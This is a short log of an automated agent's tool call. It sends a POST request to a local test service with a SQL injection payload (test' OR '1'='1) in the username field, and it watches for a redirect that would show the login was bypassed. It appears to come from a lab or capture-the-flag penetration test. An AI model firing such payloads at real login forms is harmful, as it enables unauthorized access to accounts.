# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 关注是否返回302到/password/{user}或/dashboard而非错误页面","directly_call_identifier":"sqli_username_post","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=test' OR '1'='1\u0026password=x","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32797/"}}
```

